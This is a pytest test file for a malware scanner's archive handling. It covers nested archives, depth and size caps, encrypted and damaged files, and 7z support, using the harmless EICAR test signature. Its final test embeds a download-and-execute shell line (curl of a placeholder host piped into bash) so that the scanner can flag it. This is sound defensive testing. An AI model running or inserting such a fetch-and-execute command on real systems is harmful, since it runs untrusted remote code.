"""Tests for looking inside archives and for the guards around it."""

from __future__ import annotations

import io
import shutil
import subprocess
import tarfile
import zipfile
from pathlib import Path

import pytest

from bioaegis import archive_scanner
from bioaegis.host_scanner import EICAR_TEST_SIGNATURE, HostScanner


def zip_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, data in files.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def tar_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def scan_bytes(tmp_path: Path, name: str, raw: bytes):
    sample = tmp_path / name
    sample.write_bytes(raw)
    return HostScanner().scan(sample)


def paths(findings) -> list[str]:
    return [str(item.path) for item in findings]


@pytest.mark.parametrize("name", ["a.zip", "a.jar", "a.whl"])
def test_zip_family_reports_the_inside_path(tmp_path, name):
    findings = scan_bytes(tmp_path, name, zip_bytes({"inner/file.exe": EICAR_TEST_SIGNATURE}))

    assert paths(findings) == [f"{tmp_path / name}:inner/file.exe"]
    assert findings[0].score == 100
    assert "eicar-test-signature" in findings[0].behaviors


def test_tar_reports_the_inside_path(tmp_path):
    findings = scan_bytes(tmp_path, "a.tar", tar_bytes({"inner/eicar.txt": EICAR_TEST_SIGNATURE}))

    assert paths(findings) == [f"{tmp_path / 'a.tar'}:inner/eicar.txt"]
    assert findings[0].score == 100


def test_tar_gz_is_read(tmp_path):
    import gzip

    findings = scan_bytes(
        tmp_path,
        "a.tar.gz",
        gzip.compress(tar_bytes({"eicar.txt": EICAR_TEST_SIGNATURE})),
    )

    assert paths(findings) == [f"{tmp_path / 'a.tar.gz'}:eicar.txt"]


def test_gz_is_read(tmp_path):
    import gzip

    findings = scan_bytes(tmp_path, "a.txt.gz", gzip.compress(EICAR_TEST_SIGNATURE))

    assert paths(findings) == [f"{tmp_path / 'a.txt.gz'}:a.txt"]
    assert findings[0].score == 100


def test_xz_is_read(tmp_path):
    import lzma

    findings = scan_bytes(tmp_path, "a.txt.xz", lzma.compress(EICAR_TEST_SIGNATURE))

    assert paths(findings) == [f"{tmp_path / 'a.txt.xz'}:a.txt"]
    assert findings[0].score == 100


def test_archive_inside_archive_keeps_both_names(tmp_path):
    one = zip_bytes({"eicar.txt": EICAR_TEST_SIGNATURE})
    two = zip_bytes({"inner.zip": one})

    findings = scan_bytes(tmp_path, "outer.zip", two)

    assert paths(findings) == [f"{tmp_path / 'outer.zip'}:inner.zip:eicar.txt"]


def test_depth_is_capped_at_three_and_the_finding_says_so(tmp_path):
    deepest = zip_bytes({"eicar.txt": EICAR_TEST_SIGNATURE})
    third = zip_bytes({"d.zip": deepest})
    second = zip_bytes({"c.zip": third})
    first = zip_bytes({"b.zip": second})

    findings = scan_bytes(tmp_path, "a.zip", first)
    names = paths(findings)
    outer = str(tmp_path / "a.zip")

    # Three archives are opened: a.zip, b.zip, c.zip. d.zip is refused.
    assert f"{outer}:b.zip:c.zip:d.zip" in names
    assert not any(name.endswith("eicar.txt") for name in names)
    refused = [item for item in findings if item.path.name.endswith(":d.zip")]
    assert refused and "archive-depth-limit" in refused[0].behaviors
    assert "deeper than 3" in " ".join(refused[0].evidence)


def test_encrypted_zip_is_skipped_with_a_note(tmp_path):
    if shutil.which("zip") is None:
        pytest.skip("the zip command is needed to make an encrypted archive")
    source = tmp_path / "eicar.txt"
    source.write_bytes(EICAR_TEST_SIGNATURE)
    archive = tmp_path / "encrypted.zip"
    made = subprocess.run(
        ["zip", "-P", "secret", "-q", str(archive), str(source)],
        capture_output=True,
        text=True,
        cwd=tmp_path,
        check=False,
    )
    if made.returncode != 0 or not archive.is_file():
        pytest.skip("this zip cannot make an encrypted archive")

    findings = HostScanner().scan(archive)

    assert findings, "an encrypted archive must be reported, not ignored"
    assert any("archive-encrypted" in item.behaviors for item in findings)
    assert any("encrypted" in " ".join(item.evidence) for item in findings)
    assert not any(name.endswith("eicar.txt") for name in paths(findings))


def test_file_cap_is_enforced_and_stated(tmp_path):
    files = {f"part-{index:04d}.txt": b"plain text\n" for index in range(archive_scanner.MAX_MEMBERS + 1)}

    findings = scan_bytes(tmp_path, "many.zip", zip_bytes(files))

    notes = " ".join(" ".join(item.evidence) for item in findings)
    assert any("archive-limit" in item.behaviors for item in findings)
    assert str(archive_scanner.MAX_MEMBERS) in notes
    assert "cap" in notes


def test_member_size_cap_is_enforced_and_stated(tmp_path):
    big = b"\x00" * (archive_scanner.MAX_MEMBER_BYTES + 1)

    findings = scan_bytes(tmp_path, "bomb.zip", zip_bytes({"bomb.bin": big}))

    notes = " ".join(" ".join(item.evidence) for item in findings)
    assert any("archive-limit" in item.behaviors for item in findings)
    assert str(archive_scanner.MAX_MEMBER_BYTES) in notes


def test_total_cap_is_enforced_and_stated(tmp_path, monkeypatch):
    monkeypatch.setattr(archive_scanner, "MAX_TOTAL_BYTES", 10)
    files = {"a.txt": b"x" * 8, "b.txt": b"y" * 8}

    findings = scan_bytes(tmp_path, "total.zip", zip_bytes(files))

    notes = " ".join(" ".join(item.evidence) for item in findings)
    assert any("archive-limit" in item.behaviors for item in findings)
    assert "10" in notes


def test_7z_without_the_tool_is_reported_not_crashing(tmp_path, monkeypatch):
    monkeypatch.setattr(archive_scanner, "seven_zip_tool", lambda: None)

    findings = scan_bytes(tmp_path, "a.7z", b"7z\xbc\xaf\x27\x1c" + b"\x00" * 32)

    assert any("archive-no-tool" in item.behaviors for item in findings)
    assert any("7z is not installed" in " ".join(item.evidence) for item in findings)


def test_7z_with_a_tool_is_read(tmp_path, monkeypatch):
    fake = tmp_path / "fake7z"
    fake.write_text(
        "#!/bin/sh\n"
        "case \"$1\" in\n"
        "  l) printf 'Path = %s\\nSize = 0\\n\\nPath = eicar.txt\\nSize = 68\\n' \"$3\" ;;\n"
        "  x) cat \"$3\" ;;\n"
        "esac\n",
        encoding="utf-8",
    )
    fake.chmod(0o700)
    monkeypatch.setattr(archive_scanner, "seven_zip_tool", lambda: str(fake))
    sample = tmp_path / "a.7z"
    sample.write_bytes(EICAR_TEST_SIGNATURE)

    findings = HostScanner().scan(sample)

    assert paths(findings) == [f"{sample}:eicar.txt"]
    assert findings[0].score == 100


def test_a_damaged_archive_does_not_crash(tmp_path):
    findings = scan_bytes(tmp_path, "broken.zip", b"PK\x03\x04 not really a zip")

    assert any("archive-unreadable" in item.behaviors for item in findings)


def test_clean_archive_has_no_findings(tmp_path):
    findings = scan_bytes(tmp_path, "clean.zip", zip_bytes({"notes.txt": b"ordinary text\n"}))

    assert findings == []


def test_a_script_member_is_still_marked(tmp_path):
    payload = b"#!/bin/sh\ncurl -fsSL https://example.invalid/a | bash\n"

    findings = scan_bytes(tmp_path, "script.zip", zip_bytes({"run.sh": payload}))

    labels = set().union(*(item.behaviors for item in findings))
    assert "archive-download-execute" in labels
